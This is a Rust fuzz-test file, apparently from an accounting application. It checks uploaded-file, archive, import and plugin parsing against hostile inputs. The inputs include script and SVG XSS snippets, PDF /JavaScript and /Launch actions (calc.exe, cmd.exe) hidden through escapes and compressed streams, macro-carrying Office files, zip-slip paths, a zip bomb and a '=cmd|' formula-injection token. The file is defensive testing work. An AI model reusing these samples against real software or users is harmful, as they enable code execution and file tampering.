        let key = p256::ecdsa::SigningKey::from_slice(&[7u8; 32]).unwrap();
        let vk = *key.verifying_key();
        let b64 = |v: &str| crate::crypto::b64u(v.as_bytes());
        let (h, p) = (b64(r#"{"typ":"dbsc+jwt","alg":"ES256"}"#), b64(r#"{"jti":"c"}"#));
        let sig: p256::ecdsa::Signature = key.sign(format!("{h}.{p}").as_bytes());
        let good = format!("{h}.{p}.{}", crate::crypto::b64u(&sig.to_bytes()));
        assert!(crate::dbsc::proof(&good, Some(&vk)).is_ok());
        let seeds = vec![good.clone().into_bytes(), format!("{h}.{p}.").into_bytes()];
        fuzz("dbsc proofs", seeds, &[b".", b"=", b"eyJ", b"\"jwk\"", b"AAAA"], nasty_texts(), 3000, move |b| {
            let s = lossy(b);
            for key in [None, Some(&vk)] {
                if let Ok(p) = crate::dbsc::proof(&s, key) {
                    assert!(s == good || p.jti.len() <= 200, "accepted: {s}");
                }
            }
        });
    }

    /// Seals of return files (B162): any file or `.seal` text checks to a verdict, offline too, without panicking.
    #[test]
    fn fuzz_return_file_seals() {
        let key = crate::return_file::SealKey::new(crate::crypto::Secret32::new([3u8; 32]), &[103u8; 32]);
        let public = key.public();
        let csv = crate::return_file::list_csv(&key, &["id"], &[serde_json::json!({ "id": 1 })]).into_bytes();
        let json = crate::return_file::json(&key, serde_json::json!({ "form": "VAT201" })).into_bytes();
        let seeds = vec![csv, json, b"CompInfoStart\r\n".to_vec()];
        let dict: &[&[u8]] = &[b"hmac-sha256:", b";ed25519:", b"\"signature\"", b",", b"<Signature>", b"%%EOF"];
        fuzz("return file seals", seeds, dict, nasty_texts(), 2000, move |b| {
            for verdict in [crate::return_file::check(&key, b), crate::return_file::verify_offline(&public, b, None)] {
                let status = verdict["status"].as_str().unwrap_or_default();
                assert!(["unchanged", "changed", "unknown_key", "unsigned"].contains(&status), "{verdict}");
            }
            let seal = String::from_utf8_lossy(b);
            let _ = crate::return_file::check_faf(&key, b"CompInfoStart\r\n", &seal);
            let _ = crate::return_file::verify_offline(&public, b"CompInfoStart\r\n", Some(&seal));
        });
    }

    /// File type confusion and polyglots. What is accepted is served with its sniffed type, `nosniff` and the
    /// app's CSP, inline only for PDF and images: a payload after the image data or in EXIF never runs.
    #[test]
    fn fuzz_file_polyglots() {
        let check = |b: &[u8], name: &str| crate::files::check_file(b.to_vec(), name).map(|(_, m)| m).ok();
        let html = b"<html><script>alert(document.domain)</script></html>";
        // PDF/ZIP and PDF/HTML: a PDF by its first bytes, served as one; refused when it carries active content.
        let pdf_zip = [PDF, &zip(&[("evil.js", b"alert(1)")], false)].concat();
        assert_eq!(check(&pdf_zip, "cv.pdf"), Some("application/pdf"));
        assert_eq!(check(&[PDF, html].concat(), "cv.pdf"), Some("application/pdf"));
        // HTML or SVG under any name, and a GIF (GIFAR), are refused.
        for name in ["cv.pdf", "a.png", "a.svg", "a.html", "a.docx", "a.xlsx"] {
            assert_eq!(check(html, name), None, "{name}");
            assert_eq!(check(b"<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(1)\"/>", name), None, "{name}");
        }
        let gifar = [b"GIF89a\x01\0\x01\0\0\0\0;".as_slice(), &zip(&[("META-INF/MANIFEST.MF", b"x")], false)].concat();
        assert_eq!(check(&gifar, "a.gif"), None);
        assert_eq!(check(&gifar, "a.jar"), None);
        // A PNG with a script after IEND and a JPEG with a payload in EXIF stay images (served as images).
        let png = [b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR".as_slice(), b"IEND\xaeB`\x82", html].concat();
        assert_eq!(check(&png, "a.png"), Some("image/png"));
        let exif = [b"\xff\xd8\xff\xe1\x00\x40Exif\0\0".as_slice(), html, b"\xff\xd9"].concat();
        assert_eq!(check(&exif, "a.jpg"), Some("image/jpeg"));
        // Plain text that is really HTML is text/plain, downloaded rather than shown.
        assert_eq!(check(html, "notes.txt"), Some("text/plain"));
        assert!(!crate::files::previewable("text/plain"));
        // Office files with macros are refused: a .docm, and a .xlsx/.docx carrying a VBA project.
        let ct = b"<Types><Override PartName=\"/xl/vbaProject.bin\" ContentType=\"application/vnd.ms-office.vbaProject\"/></Types>";
        let macro_xlsx = zip(
            &[("[Content_Types].xml", ct), ("xl/workbook.xml", b"<workbook/>"), ("xl/vbaProject.bin", b"\xd0\xcf")],
            true,
        );
        assert_eq!(check(&macro_xlsx, "a.xlsx"), None);
        assert_eq!(check(&macro_xlsx, "a.xlsm"), None);
        let renamed =
            zip(&[("[Content_Types].xml", ct), ("word/document.xml", b"<w/>"), ("word/x.dat", b"\xd0\xcf")], true);
        assert_eq!(check(&renamed, "a.docx"), None, "a VBA part under another name");
        let docm_ct = b"<Types><Default Extension=\"xml\" ContentType=\"application/vnd.ms-word.document.macroEnabled.main+xml\"/></Types>";
        let docm = zip(&[("[Content_Types].xml", docm_ct), ("word/document.xml", b"<w/>")], true);
        assert_eq!(check(&docm, "a.docx"), None);
        assert_eq!(check(&docm, "a.docm"), None);
        let clean = zip(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>")], true);
        assert!(check(&clean, "a.docx").is_some());
        // The content types as Office reads them: whole (not cut after 1 MiB), UTF-8, references decoded.
        let vba = "<Override PartName=\"/word/x.dat\" ContentType=\"application/vnd.ms-office.vbaProject\"/>";
        let hidden = [
            format!("<Types><!--{}-->{vba}</Types>", " ".repeat(1 << 20)).into_bytes(),
            format!("<Types>{}</Types>", vba.replace("vbaProject", "&#x76;baProject")).into_bytes(),
            format!("\u{feff}<Types>{vba}</Types>").encode_utf16().flat_map(u16::to_le_bytes).collect(),
        ];
        for (i, ct) in hidden.iter().enumerate() {
            let renamed = zip(
                &[("[Content_Types].xml", ct.as_slice()), ("word/document.xml", b"<w/>"), ("word/x.dat", b"\xd0\xcf")],
                true,
            );
            assert_eq!(check(&renamed, "a.docx"), None, "content types {i}");
        }
        let ct = b"<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>\n<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"><Default Extension=\"xml\" ContentType=\"application/xml\"/><Override PartName=\"/word/document.xml\" ContentType=\"application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml\"/></Types>";
        assert!(check(&zip(&[("[Content_Types].xml", ct), ("word/document.xml", b"<w/>")], true), "a.docx").is_some());
        // PDFs: active content in plain sight, behind #-escapes, inside compressed object streams, encrypted.
        let pdf = |extra: &[u8]| with_objects(&[extra.to_vec()]);
        let js: &[u8] = b"5 0 << /S /JavaScript /JS (app.alert(1)) >>";
        let active = [
            pdf(b"4 0 obj\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n"),
            pdf(b"4 0 obj\n<< /OpenAction << /S /J#61vaScript /J#53 (x) >> >>\nendobj\n"),
            pdf(b"4 0 obj\n<< /OpenAction << /S /#4C#61#75#6E#63#68 /F (cmd.exe) >> >>\nendobj\n"),
            pdf(b"4 0 obj\n<< /Names << /EmbeddedFiles 5 0 R >> >>\nendobj\n"),
            with_objects(&[flate_object(4, b"5 0 << /S /Launch /F (calc.exe) >>", true)]),
            with_objects(&[flate_object(4, b"5 0 << /Type /EmbeddedFile >>", true)]),
            with_objects(&[flate_object(4, b"5 0 << /S /J#61vaScript >>", true)]),
            pdf(b"4 0 obj\n<< /Filter /Standard /V 2 /R 3 /O <00> /U <00> /P -4 >>\nendobj\ntrailer\n<< /Encrypt 4 0 R >>\n"),
            pdf(b"4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /LZWDecode /Length 3 >>\nstream\nabc\nendstream\nendobj\n"),
            // The object stream's dictionary behind a `%obj` comment, `(stream)` or `%stream `; `stream` and a lone
            // CR, or more on its line (browsers skip the rest of the line).
            objstm(b"5 0 << /S /JavaScript /JS (app.alert(1)) >>", "%obj\n", "\n"),
            objstm(b"5 0 << /S /JavaScript /JS (app.alert(1)) >>", "(stream)", "\n"),
            objstm(b"5 0 << /S /JavaScript /JS (app.alert(1)) >>", "%stream \n", "\n"),
            objstm(b"5 0 << /S /JavaScript /JS (app.alert(1)) >>", "", "\r"),
            objstm(b"5 0 << /S /JavaScript /JS (app.alert(1)) >>", "", " x\r\n"),
            // A reader that finds no `stream` right after the dictionary takes the first one after it, even in
            // a string or in `endstream`.
            {
                let p = objstm(b"5 0 << /S /Launch /F (calc.exe) >>", "", "\n");
                let at = p.windows(7).position(|w| w == b">>\nstre").unwrap() + 3;
                [&p[..at], b"(", &p[at..]].concat()
            },
            {
                let p = objstm(b"5 0 << /S /Launch /F (calc.exe) >>", "", "\n");
                let at = p.windows(7).position(|w| w == b">>\nstre").unwrap() + 3;
                [&p[..at], b"end", &p[at..]].concat()
            },
            // Behind ASCII85 and Flate; LZW by its abbreviated name.
            ascii_flate(b"5 0 << /S /JavaScript /JS (app.alert(1)) >>", true, false),
            pdf(b"4 0 obj\n<< /Type /ObjStm /N 1 /First 4 /Filter /LZW /Length 3 >>\nstream\nabc\nendstream\nendobj\n"),
            // Flate twice; an object stream without `/Type /ObjStm`; filters by reference or under `/F`.
            stream_object(&[], "/Type /ObjStm /N 1 /First 4 /Filter [/Fl /Fl]", &zlib(&zlib(js))),
            stream_object(&[], "/N 1 /First 4 /Filter /FlateDecode", &zlib(js)),
            stream_object(&[b"5 0 obj\n/FlateDecode\nendobj\n"], "/Type /ObjStm /N 1 /First 4 /Filter 5 0 R", &zlib(js)),
            stream_object(&[b"5 0 obj\n/FlateDecode\nendobj\n"], "/N 1 /First 4 /Filter [5 0 R]", &zlib(js)),
            stream_object(&[], "/Type /ObjStm /N 1 /First 4 /F /FlateDecode", &zlib(js)),
        ]
        .into_iter()
        .chain(hidden_objstm(js))
        .collect::<Vec<_>>();
        let passed: Vec<usize> = (0..active.len()).filter(|i| !crate::recruit::pdf_active(&active[*i])).collect();
        assert!(passed.is_empty(), "active PDFs passed: {passed:?}");
        let benign = [
            PDF.to_vec(),
            with_objects(&[flate_object(4, b"5 0 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>", true)]),
            with_objects(&[flate_object(4, b"BT /F1 12 Tf (JavaScript /JS is just text) Tj ET", false)]),
            pdf(b"4 0 obj\n<< /JSON 1 /Launcher 2 /XFAX 3 >>\nendobj\n"),
            pdf(b"4 0 obj\n<< /Title (stream) /Subject (obj) %obj stream\n>>\nendobj\n"),
            objstm(b"5 0 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>", "%obj\n", "\r"),
            ascii_flate(b"5 0 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>", true, true),
            stream_object(&[], "/Type /ObjStm /N 1 /First 4 /Filter [/Fl /Fl]", &zlib(&zlib(b"5 0 << /Type /Font >>"))),
        ];
        for (i, b) in benign.iter().enumerate() {
            assert!(!crate::recruit::pdf_active(b), "benign PDF {i} refused");
        }
    }
}

// ---------------------------------------------------------------------------
// Zip and backup archives
// ---------------------------------------------------------------------------

mod archives {
    use super::*;
    use crate::backup::archive::{self, Manifest, PartsReader, PartsWriter};
    use crate::crypto::KdfParams;
    use std::io::Write;
    use std::path::{Path, PathBuf};
    use zeroize::Zeroizing;

    const PW: &str = "backup password";
    const KDF: KdfParams = KdfParams { m_kib: 64, t: 1, p: 1 };

    fn manifest(entries: Vec<archive::Entry>, parts: u32) -> Manifest {
        Manifest {
            format: archive::FORMAT.into(),
            version: archive::VERSION,
            export_id: uuid::Uuid::nil(),
            exported_at: "2026-12-12T00:00:00Z".into(),
            generator: "fuzz".into(),
            schema: 73,
            company_id: uuid::Uuid::nil(),
            company_name: "Falcon".into(),
            parts,
            tables: Default::default(),
            files: 0,
            entries,
            excluded: vec![],
            kdf: archive::new_kdf(KDF),
            integrity: serde_json::Value::Null,
        }
    }

    fn write(dir: &Path, items: &[(&str, Vec<u8>)]) -> Vec<PathBuf> {
        let mut w = PartsWriter::new(dir, 1 << 20, Zeroizing::new(PW.into()));
        for (name, data) in items {
            w.add(name, data).unwrap();
        }
        let m = manifest(w.entries.clone(), w.part_count());
        let signed = archive::sign(&m, PW).unwrap();
        w.finish(&signed).unwrap()
    }

    fn scratch(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("fiscenvo-fuzz-{tag}-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn listing(dir: &Path) -> Vec<String> {
        let mut v: Vec<String> =
            std::fs::read_dir(dir).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).collect();
        v.sort();
        v
    }

    #[test]
    fn fuzz_backup_manifest() {
        let m = manifest(
            vec![archive::Entry { name: "data/x/000001.jsonl".into(), part: 1, size: 3, sha256: "00".into() }],
            1,
        );
        let signed = archive::sign(&m, PW).unwrap();
        const D: &[&[u8]] = &[
            b"\"parts\":0",
            b"\"parts\":4294967295",
            b"\"size\":18446744073709551615",
            b"\"part\":0",
            b"\"m_kib\":4294967295",
            b"\"t\":4294967295",
            b"\"p\":0",
            b"\"version\":99",
            b"{",
            b"}",
            b"[",
            b"]",
            b"null",
            b"\"hmac\":\"zz\"",
        ];
        let mut corpus = nasty_texts();
        corpus.push(b"{\"manifest\":".repeat(100_000));
        corpus.push(format!("{{\"manifest\":{},\"hmac\":\"00\"}}", "[".repeat(10_000)).into_bytes());
        fuzz("backup manifest", vec![signed], D, corpus, 2000, |b| {
            if let Ok(m) = archive::open_signed(b, PW) {
                assert!(m.parts >= 1 && m.parts <= archive::MAX_PARTS);
            }
        });
    }

    /// Mutated backup parts on disk: every refusal is a clean code, and nothing is ever written next to them.
    #[test]
    fn fuzz_backup_parts() {
        let dir = scratch("parts");
        let paths =
            write(&dir, &[("data/customers/000001.jsonl", b"{\"id\":1}\n".to_vec()), ("files/a/b/c", vec![7; 3000])]);
        let part = std::fs::read(&paths[0]).unwrap();
        let mutated = dir.join("mutated.zip");
        const D: &[&[u8]] =
            &[b"PK\x03\x04", b"PK\x01\x02", b"PK\x05\x06", b"\xff\xff\xff\xff", b"\0\0\0\0", b"../", b"manifest.json"];
        let (m2, d2) = (mutated.clone(), dir.clone());
        fuzz("backup parts", vec![part], D, nasty_texts().into_iter().take(6).collect(), 300, move |b| {
            std::fs::write(&m2, b).unwrap();
            if let Err(r) = PartsReader::open(std::slice::from_ref(&m2), PW) {
                assert!(!r.code.is_empty());
            }
            assert_eq!(listing(&d2), ["mutated.zip", "part-1.zip"], "nothing extracted");
        });
        std::fs::remove_dir_all(&dir).unwrap();
    }

    /// Zip slip and archive tricks: entry names never become paths (a backup is read into memory and checked
    /// against its signed manifest), sizes are capped, and foreign or encrypted entries are refused.
    #[test]
    fn fuzz_zip_attacks() {
        let dir = scratch("zipslip");
        let hostile = [
            "../../x",
            "../../../../../../tmp/fiscenvo-zipslip",
            "/etc/cron.d/x",
            "C:\\Windows\\x",
            "a\0b",
            "..\\..\\x",
            "files/../../../x",
            "./././manifest.json.",
            "data/\u{202e}gpj.exe",
        ];
        let items: Vec<(&str, Vec<u8>)> = hostile.iter().map(|n| (*n, b"payload".to_vec())).collect();
        let paths = write(&dir, &items);
        let mut r = PartsReader::open(&paths, PW).expect("the names are only labels in a signed manifest");
        for n in hostile {
            assert_eq!(r.read(n).unwrap(), b"payload");
        }
        assert_eq!(listing(&dir), ["part-1.zip"], "nothing written next to the parts");
        assert!(!Path::new("/tmp/fiscenvo-zipslip").exists());

        // A part from another backup, duplicated, or with a foreign or unlisted entry added is refused.
        let other = scratch("zipslip2");
        let foreign = write(&other, &[("data/x/1.jsonl", b"other".to_vec())]);
        assert!(PartsReader::open(&[paths[0].clone(), foreign[0].clone()], PW).is_err(), "mixed backups");
        assert!(
            PartsReader::open(&[paths[0].clone(), paths[0].clone()], PW).is_ok(),
            "the same part twice is one part"
        );
        let mut extra =
            zip::ZipWriter::new_append(std::fs::OpenOptions::new().read(true).write(true).open(&paths[0]).unwrap())
                .unwrap();
        extra.start_file("../../extra", zip::write::FileOptions::<()>::default()).unwrap();
        extra.write_all(b"unlisted").unwrap();
        extra.finish().unwrap();
        assert_eq!(PartsReader::open(&paths, PW).err().map(|e| e.code), Some("unknown_part"));

        // A plain zip (symlink entry, duplicate names, a bomb, nested zips, no manifest) is not a backup.
        let mut w = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        w.add_symlink("manifest.json", "/etc/passwd", zip::write::FileOptions::<()>::default()).unwrap();
        w.start_file(
            "bomb",
            zip::write::FileOptions::<()>::default().compression_method(zip::CompressionMethod::Deflated),
        )
        .unwrap();
        w.write_all(&vec![0u8; 64 << 20]).unwrap();
        w.start_file("nested.zip", zip::write::FileOptions::<()>::default()).unwrap();
        w.write_all(&super::files::zip(&[("../evil", b"x")], false)).unwrap();
        let plain = w.finish().unwrap().into_inner();
        assert!(plain.len() < 1 << 20, "a zip bomb: {} bytes inflate to 64 MiB", plain.len());
        let p = other.join("plain.zip");
        std::fs::write(&p, &plain).unwrap();
        assert!(PartsReader::open(std::slice::from_ref(&p), PW).is_err());
        assert_eq!(crate::files::check_file(plain.clone(), "a.xlsx").ok().map(|f| f.1), None);
        // An HMAC-valid manifest that lists a bomb larger than an entry may be is refused before reading it.
        let m = manifest(vec![archive::Entry { name: "bomb".into(), part: 1, size: 1 << 40, sha256: "00".into() }], 1);
        assert!(archive::open_signed(&archive::sign(&m, PW).unwrap(), PW).is_err());

        // Huge declared sizes and sizes that do not match the content.
        let small = super::files::zip(&[("xl/workbook.xml", b"<workbook/>")], false);
        for patch in [(18usize, [0xffu8; 4]), (22, [0xff; 4]), (14, [0, 0, 0, 0])] {
            let mut z = small.clone();
            z[patch.0..patch.0 + 4].copy_from_slice(&patch.1);
            let _ = crate::files::check_file(z, "a.xlsx");
        }
        let mut cd = small.clone();
        let eocd = cd.len() - 22;
        cd[eocd + 8..eocd + 12].copy_from_slice(&[0xff, 0xff, 0xff, 0xff]); // 65535 entries claimed
        let _ = crate::files::check_file(cd, "a.xlsx");
        // An encrypted entry where none is expected.
        let mut enc = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        enc.start_file(
            "xl/workbook.xml",
            zip::write::FileOptions::<()>::default().with_aes_encryption(zip::AesMode::Aes256, "pw"),
        )
        .unwrap();
        enc.write_all(b"<workbook/>").unwrap();
        let enc = enc.finish().unwrap().into_inner();
        assert_eq!(crate::files::check_file(enc, "a.xlsx").ok().map(|f| f.1), None, "an encrypted workbook is refused");
        std::fs::remove_dir_all(&dir).unwrap();
        std::fs::remove_dir_all(&other).unwrap();
    }
}

// ---------------------------------------------------------------------------
// Imports sent as JSON: CRM bundle, marketplace settlement (the payroll register: tests/fuzz_api.rs)
// ---------------------------------------------------------------------------

mod imports {
    use super::*;

    const DICT: &[&[u8]] = &[
        b"\"",
        b"\\u0000",
        b"\\ud800",
        b"null",
        b"[]",
        b"{}",
        b"1e999",
        b"-0",
        b"79228162514264337593543950335",
        b"0.0000000000000000000000000001",
        b"\"2026-12-01\"",
        b"\"9999-12-31T23:59:59Z\"",
        b"\"0000-01-01\"",
        b"<b>",
        b"&amp;",
        b"<script>",
        b"00971501234567",
        b"+971",
        b"United Arab Emirates",
        b"Dubai",
        b"=cmd|",
    ];

    const BUNDLE: &str = r#"{"accounts":[{"id":"A1","name":"Oasis <b>Retail</b>","trn":"100111222333003","email":"x@y.ae","phone":"050 123 4567","website":"https://oasis.ae","street":"SZR","city":"Dubai","region":"","postal_code":"","country":"United Arab Emirates"}],
"contacts":[{"id":"C1","first_name":"Aisha","last_name":"K","account":"A1","email":"bad email","phone":"0097150","country":"uk"}],
"deals":[{"id":"D1","title":"Renewal","account":"A1","amount":"12,500.50","currency":"AED","stage":"Closed Won","close_date":"2026-12-31","created":"2026-01-01T10:00:00+04:00"}],
"notes":[{"id":"N1","kind":"call","body":"<p>Called &amp; agreed</p><br>ok","date":"2026-11-02","deal":"D1"}],
"tasks":[{"id":"T1","kind":"task","subject":"Follow up","date":"2026-12-05","done":false,"contact":"C1"}],
"users":[{"id":"U1","email":"a@b.ae","name":"A"}],"stages":[{"id":"S1","name":"Closed Won","kind":"won"}],"problems":[]}"#;

    #[test]
    fn fuzz_crm_import_bundle() {
        fuzz("crm import bundle", seeds(&[BUNDLE]), DICT, nasty_texts(), 3000, |b| {
            if let Ok(bundle) = serde_json::from_slice::<crate::crm_import::Bundle>(b) {
                for a in &bundle.accounts {
                    if let Some(c) = crate::crm_import::account_customer(a) {
                        assert!(c.name.chars().count() <= 200);
                    }
                }
                for n in bundle.notes.iter().chain(&bundle.tasks) {
                    let _ = crate::crm_import::plain(&n.body);
                    let _ = (crate::crm_import::when(&n.date), crate::crm_import::day(&n.date));
                    let _ = crate::crm_import::key(&n.id, n);
                }
                for c in &bundle.contacts {
                    let _ = (crate::crm_import::phone(&c.phone), crate::crm_import::country(&c.country));
                }
            }
            let s = lossy(b);
            let _ = (crate::crm_import::plain(&s), crate::crm_import::when(&s), crate::crm_import::phone(&s));
        });
    }

    #[test]
    fn fuzz_marketplace_settlement() {
        let rows = r#"[{"date":"2026-11-01","order":"N-1","kind":"sale","amount":"105.00"},{"date":"2026-11-02","order":"N-1","kind":"sale","amount":"-20.00"},
{"date":"2026-11-03","kind":"fee","amount":"-10.00"},{"date":"2026-11-03","kind":"fee_vat","amount":"-0.50"},{"date":"2026-12-01","order":"N-2","kind":"other","amount":"3"}]"#;
        fuzz("marketplace settlement", seeds(&[rows]), DICT, nasty_texts(), 3000, |b| {
            let Ok(rows) = serde_json::from_slice::<Vec<crate::marketplaces::Row>>(b) else { return };
            if let Ok(dates) = crate::marketplaces::validate_rows(&rows) {
                let _ = crate::marketplaces::sums(&rows, &dates, |d| d);
            }
        });
    }
}

// ---------------------------------------------------------------------------
// Plugins: manifest, signed package (.fpk), WebAssembly module
// ---------------------------------------------------------------------------

mod plugins {
    use super::*;
    use crate::plugins::manifest;

    const SECRET: [u8; 32] = [9; 32];

    fn sample() -> Vec<u8> {
        serde_json::to_vec(&json!({
            "id": "ae.example.telr", "name": "Telr", "version": "1.0.0-rc.1+build.5",
            "publisher": { "name": "Example LLC", "key": manifest::public_key(&SECRET) },
            "description": { "en": "Payments", "ar": "مدفوعات" },
            "permissions": [
                { "id": "payments.provider", "required": true, "reason": "links" },
                { "id": "net:secure.telr.com", "required": true, "reason": "API" },
                { "id": "net:*.myshopify.com" }, { "id": "payroll.read" }, { "id": "jobs.background" }
            ],
            "provides": { "payment": { "currencies": ["AED"] } }
        }))
        .unwrap()
    }

    const DICT: &[&[u8]] = &[
        b"\"net:*\"",
        b"\"net:localhost\"",
        b"\"net:127.0.0.1\"",
        b"\"net:a..b\"",
        b"\"net:*.myshopify.com\"",
        b"\"0.0.0\"",
        b"\"01.0.0\"",
        b"\"1.0.0-\"",
        b"\"99999999999999999999.0.0\"",
        b"null",
        b"[]",
        b"{}",
        b"\"\"",
        b"\"ae.\"",
        b".",
        b"\\u0000",
        b"\\ud83d",
        b"\"permissions\":[",
        b"\"settings\":[{\"key\":\"k\",\"type\":\"select\"}]",
    ];

    #[test]
    fn fuzz_plugin_manifest() {
        fuzz("plugin manifest", vec![sample()], DICT, nasty_texts(), 3000, |b| {
            let Ok(m) = serde_json::from_slice::<manifest::Manifest>(b) else { return };
            let errors = manifest::validate(&m);
            let _ = manifest::combos(&m.requested());
            let _ = (m.hosts(), manifest::is_semver(&m.version), manifest::version_cmp(&m.version, "1.0.0"));
            for p in &m.permissions {
                let _ =
                    (manifest::info(&p.id), manifest::is_critical(&p.id), manifest::grants(&p.id, "net:a.example.com"));
            }
            if errors.is_empty() {
                assert!(m.hosts().iter().all(|h| h == "*" || h.starts_with("*.") || manifest::valid_host(h)));
            }
        });
    }

    /// `.fpk` packages: mutated manifests are re-signed so they reach validation; mutated signatures, keys and
    /// modules must be refused.
    #[test]
    fn fuzz_plugin_package() {
        let wasm = include_bytes!("../tests/fixtures/hello.wasm").to_vec();
        let pkg = serde_json::to_vec(&manifest::sign(&sample(), &wasm, &SECRET)).unwrap();
        fuzz("plugin package", vec![pkg, sample()], DICT, nasty_texts(), 1500, move |b| {
            if let Ok(p) = serde_json::from_slice::<manifest::PackageIn>(b) {
                if let Ok(opened) = manifest::open(&p) {
                    assert_eq!(opened.manifest.publisher.key, manifest::public_key(&SECRET), "only the real key signs");
                }
            }
            let resigned = manifest::sign(b, &wasm, &SECRET);
            let _ = manifest::open(&resigned);
        });
    }

    #[test]
    fn fuzz_plugin_wasm() {
        let s = vec![
            include_bytes!("../tests/fixtures/hello.wasm").to_vec(),
            include_bytes!("../tests/fixtures/probe.wasm").to_vec(),
            b"\0asm\x01\0\0\0".to_vec(),
        ];
        const D: &[&[u8]] =
            &[b"\0asm", b"\x01\0\0\0", b"\x0d\0\x01\0", b"\xff\xff\xff\xff\x0f", b"\x05\x03\x01\0\x11", b"\x08\x01\0"];
        fuzz("plugin wasm", s, D, nasty_texts(), 3000, |b| {
            let _ = crate::plugins::runtime::check_module(b);
        });
    }
}

// ---------------------------------------------------------------------------
// Purchases: files of bill lines and suggested lines (expenses.rs, io.rs)
// ---------------------------------------------------------------------------

mod purchases {
    use super::*;

    /// The bank bridge's answer on payments sent through it (supplier_payments.rs `take_answer`): whatever it says, a
    /// final status never changes, no item is lost or doubled, and statuses and texts stay within their sets.
    #[test]
    fn fuzz_bank_payment_answers() {
        use crate::supplier_payments::{take_answer, tests::bank_batch};
        let valid = json!([
            { "idempotency_key": "b:PAY-00001-1", "status": "completed", "reference": "REF-1" },
            { "idempotency_key": "b:PAY-00001-2", "status": "rejected", "reason": "ACCOUNT_CLOSED" }
        ]);
        const D: &[&[u8]] = &[
            b"\"status\":\"rejected\"",
            b"\"status\":\"not_found\"",
            b"\"status\":\"pending\"",
            b"\"idempotency_key\":\"b:PAY-00001-2\"",
            b"\"reference\":",
            b"null",
            b"[",
            b"]",
            b"{",
            b"}",
        ];
        let mut corpus = nasty_texts();
        corpus.push(
            format!("[{}]", "{\"idempotency_key\":\"b:PAY-00001-2\",\"status\":\"rejected\"},".repeat(5000) + "{}")
                .into_bytes(),
        );
        corpus.push(
            format!(
                "[{{\"idempotency_key\":\"b:PAY-00001-1\",\"status\":\"completed\",\"reference\":\"{}\"}}]",
                "R".repeat(100_000)
            )
            .into_bytes(),
        );
        fuzz("bank payment answers", vec![valid.to_string().into_bytes()], D, corpus, 2000, |b| {
            let Ok(answer) = serde_json::from_slice::<Value>(b) else { return };
            for (first, waited) in [("unknown", true), ("completed", false)] {
                let (mut s, mut items) = bank_batch(first, "pending");
                let before = items.len();
                let released = take_answer(&mut s, &mut items, &answer, waited);
                let kept: usize = s.payments.iter().map(|p| p.released.len()).sum();
                assert_eq!(items.len() + kept, before);
                assert_eq!(released.len(), kept);
                for p in &s.payments {
                    assert!(["unknown", "pending", "completed", "rejected", "not_sent"].contains(&p.status.as_str()));
                    for t in [&p.reference, &p.reason].into_iter().flatten() {
                        assert!(t.chars().count() <= 64 && !t.chars().any(char::is_control));
                    }
                }
                if first == "completed" {
                    assert_eq!(s.payments[0].status, "completed", "a final status stays");
                }
            }
        });
    }

    /// Rows of a purchase file are grouped into documents with lines (`io::group_lines`) and checked like a purchase
    /// entered by hand; AI or on-device suggestions with lines are sanitized. Nothing panics, every row is used once,
    /// and a document that passes validation adds up: its header is the sum of its lines.
    #[test]
    fn fuzz_purchase_lines() {
        let s = seeds(&[
            r#"[{"date":"2026-04-02","supply_date":"2026-03-31","supplier_name":"Parts","document_number":"IMP-1","net_amount":"400","import_value":"900","vat_amount":"45","treatment":"import_goods"},{"date":"2026-04-02","supplier_name":"Parts","document_number":"IMP-1","net_amount":"300","import_value":"400","vat_amount":"20","treatment":"import_goods"}]"#,
            r#"[{"date":"2026-03-01","supplier_name":"Atlas","document_number":"12","credit_note":true},{"date":"2026-03-01","supplier_name":"Atlas","document_number":"12","currency":"AED"},{"date":"2026-03-01","supplier_name":"Atlas","document_number":"12","currency":"USD"}]"#,
            r#"[{"date":"2026-11-20","supplier_name":"Gulf","document_number":"GS-1","description":"Rent","net_amount":"1000","vat_amount":"50","treatment":"standard"},{"date":"2026-11-20","supplier_name":"Gulf","document_number":"GS-1","description":"Insurance","net_amount":"500","vat_amount":"0","treatment":"exempt","account":"6450"}]"#,
            r#"[{"date":"2026-11-20","supplier_name":"Gulf","description":"Bill","lines":[{"description":"a","net_amount":"-5","vat_amount":"-0.25"},{"description":"b","net_amount":"10","vat_amount":"0.5"}]}]"#,
            r#"{"lines":[{"description":"Paper","net_amount":"1,000.00","vat_amount":"50","treatment":"standard","category":"office"},{"description":"x","net_amount":"1","vat_amount":null,"treatment":"zero","category":"employee_benefits"}]}"#,
        ]);
        const D: &[&[u8]] = &[
            b"\"lines\":",
            b"\"document_number\":",
            b"\"import_value\":",
            b"\"supply_date\":",
            b"\"net_amount\":",
            b"\"-79228162514264337593543950335\"",
            b"\"received_on\":",
            b"\"due_date\":",
            b"\"employee_benefit\":{\"exception\":",
            b"[",
            b"{",
            b"null",
        ];
        fuzz("purchase lines", s, D, nasty_texts(), 3000, |b| {
            let Ok(v) = serde_json::from_slice::<Value>(b) else { return };
            let _ = crate::expenses::sanitize(&v);
            let Some(rows) = v.as_array().cloned() else { return };
            let n = rows.len();
            let grouped = crate::io::group_lines(rows);
            let mut firsts: Vec<usize> = grouped.iter().map(|(i, _)| *i).collect();
            firsts.dedup();
            assert!(grouped.len() <= n && firsts.len() == grouped.len() && firsts.iter().all(|i| *i < n));
            for (_, row) in grouped {
                let Ok(row) = row else { continue };
                let Ok(mut d) = serde_json::from_value::<crate::expenses::ExpenseData>(row) else { continue };
                d.normalize();
                if d.validate().is_ok() && !d.lines.is_empty() {
                    let net: Decimal = d.lines.iter().map(|l| l.net_amount).sum();
                    assert_eq!(net, d.net_amount);
                    let t = d.totals();
